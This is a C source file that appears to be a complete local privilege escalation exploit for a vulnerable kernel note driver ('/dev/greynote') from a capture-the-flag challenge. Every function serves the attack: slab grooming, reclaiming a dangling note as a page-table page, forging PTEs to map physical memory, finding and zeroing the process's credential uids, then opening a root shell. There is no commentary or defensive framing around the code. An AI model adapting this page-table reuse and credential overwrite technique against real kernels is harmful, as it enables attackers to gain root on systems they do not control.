#define _GNU_SOURCE

#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

/* Values used by the challenge. */
enum {
	PAGE       = 0x1000,
	PTE_PAGE   = 0x200000,       /* 512 PTEs cover 2 MiB */
	NOTE_SIZE  = 0x400,
	PTE_COUNT  = NOTE_SIZE / sizeof(uint64_t),
	GROOM      = 2048,
};

#define AREA_SIZE  (1024UL << 20)
#define RAM_BEGIN  0x1000000UL
#define RAM_END    0x20000000UL
#define PTE_FLAGS  0x267ULL       /* present, user, writable, _PAGE_SPECIAL */
#define MY_UID     1000U

struct note_request {
	unsigned long index;
	unsigned long size;
	void *buffer;
};

#define NOTE_ALLOC _IOW('g', 0x10, unsigned long)
#define NOTE_FREE  _IOW('g', 0x11, unsigned long)
#define NOTE_EDIT  _IOWR('g', 0x12, struct note_request)
#define NOTE_READ  _IOWR('g', 0x13, struct note_request)

static int dev_fd;

static void fail(const char *what)
{
	perror(what);
	exit(EXIT_FAILURE);
}

static int note_alloc(unsigned long index)
{
	return ioctl(dev_fd, NOTE_ALLOC, index);
}

static int note_free(unsigned long index)
{
	return ioctl(dev_fd, NOTE_FREE, index);
}

static int note_edit(unsigned long index, void *buffer, unsigned long size)
{
	struct note_request request = { index, size, buffer };
	return ioctl(dev_fd, NOTE_EDIT, &request);
}

static int note_read(unsigned long index, void *buffer, unsigned long size)
{
	struct note_request request = { index, size, buffer };
	return ioctl(dev_fd, NOTE_READ, &request);
}

static void pin_to_cpu_zero(void)
{
	cpu_set_t cpus;

	CPU_ZERO(&cpus);
	CPU_SET(0, &cpus);
	if (sched_setaffinity(0, sizeof(cpus), &cpus) < 0)
		fail("sched_setaffinity");
}

/* A reclaimed note looks like a dense array of valid user PTEs. */
static int looks_like_pte_page(const uint64_t *entries)
{
	int valid = 0;

	for (int i = 0; i < PTE_COUNT; i++) {
		uint64_t entry = entries[i];
		if ((entry & 1) && (entry & 4) && ((entry >> 12) & ((1ULL << 40) - 1)))
			valid++;
	}
	return valid > PTE_COUNT / 2;
}

/* Fill and free enough notes to return their backing slabs to the buddy. */
static void groom_and_free(void)
{
	for (unsigned long i = 0; i < GROOM; i++)
		if (note_alloc(i) < 0)
			fail("NOTE_ALLOC");

	for (unsigned long i = 0; i < GROOM; i++)
		if (note_free(i) < 0)
			fail("NOTE_FREE");
}

/* Fault anonymous memory until one dangling note aliases a PTE page. */
static int find_reclaimed_note(char *area, long *note, char **region)
{
	uint64_t entries[PTE_COUNT];

	for (char *r = area; r < area + AREA_SIZE; r += PTE_PAGE) {
		/* One byte per page is enough to allocate every PTE in this range. */
		for (unsigned long offset = 0; offset < PTE_PAGE; offset += PAGE)
			r[offset] = 1;

		for (long i = 0; i < GROOM; i++) {
			if (note_read(i, entries, NOTE_SIZE) == 0 &&
			    looks_like_pte_page(entries)) {
				*note = i;
				*region = r;
				return 0;
			}
		}
	}
	return -1;
}

/* The note contains 128 of the 512 PTEs. Find which quarter starts at V0. */
static char *find_window(long note, char *region)
{
	uint64_t old_entries[PTE_COUNT];

	if (note_read(note, old_entries, NOTE_SIZE) < 0)
		return NULL;

	for (int quarter = 0; quarter < 4; quarter++) {
		char *candidate = region + quarter * PTE_COUNT * PAGE;
		uint64_t new_entries[PTE_COUNT];

		madvise(candidate, PAGE, MADV_DONTNEED);
		if (note_read(note, new_entries, NOTE_SIZE) == 0 &&
		    new_entries[0] != old_entries[0])
			return candidate;
	}
	return NULL;
}

/* Map physical memory through the forged PTEs and look for our struct cred. */
static int find_our_cred(long note, char *window)
{
	uint64_t forged_ptes[PTE_COUNT];

	for (uint64_t frame = RAM_BEGIN / PAGE;
	     frame < RAM_END / PAGE;
	     frame += PTE_COUNT) {
		madvise(window, PTE_COUNT * PAGE, MADV_DONTNEED);

		for (int i = 0; i < PTE_COUNT; i++)
			forged_ptes[i] = (frame + i) * PAGE | PTE_FLAGS;
		if (note_edit(note, forged_ptes, NOTE_SIZE) < 0)
			continue;

		for (int page = 0; page < PTE_COUNT; page++) {
			uint32_t *words = (uint32_t *)(window + (unsigned long)page * PAGE);

			for (int offset = 2; offset < (int)(PAGE / sizeof(uint32_t)) - 8; offset++) {
				uint64_t usage;
				int matched = 1;

				for (int id = 0; id < 8; id++)
					if (words[offset + id] != MY_UID)
						matched = 0;
				if (!matched)
					continue;

				/* cred->usage is two u32 values before the uid fields. */
				memcpy(&usage, &words[offset - 2], sizeof(usage));
				if (usage == 0 || usage > 0x1000)
					continue;

				for (int id = 0; id < 8; id++)
					words[offset + id] = 0;
				if (getuid() == 0)
					return 1;
			}
		}
	}
	return 0;
}

int main(void)
{
	char *raw, *area, *region, *window;
	long dangling_note;

	dev_fd = open("/dev/greynote", O_RDWR);
	if (dev_fd < 0)
		fail("open /dev/greynote");

	pin_to_cpu_zero();
	groom_and_free();

	raw = mmap(NULL, AREA_SIZE + PTE_PAGE, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
	if (raw == MAP_FAILED)
		fail("mmap");
	area = (char *)(((uintptr_t)raw + PTE_PAGE - 1) & ~(PTE_PAGE - 1));

	if (find_reclaimed_note(area, &dangling_note, &region) < 0) {
		fprintf(stderr, "[-] no note was reused as a page table\n");
		return 1;
	}
	printf("[+] dangling note %ld aliases a PTE page at %p\n",
	       dangling_note, (void *)region);

	window = find_window(dangling_note, region);
	if (!window) {
		fprintf(stderr, "[-] could not find the PTE window\n");
		return 1;
	}
	printf("[+] forged PTE window: %p\n", (void *)window);

	if (!find_our_cred(dangling_note, window)) {
		fprintf(stderr, "[-] credential was not found\n");
		return 1;
	}

	printf("[+] uid=%d euid=%d\n", getuid(), geteuid());
	execl("/bin/sh", "sh", "-i", NULL);
	fail("execl");
}
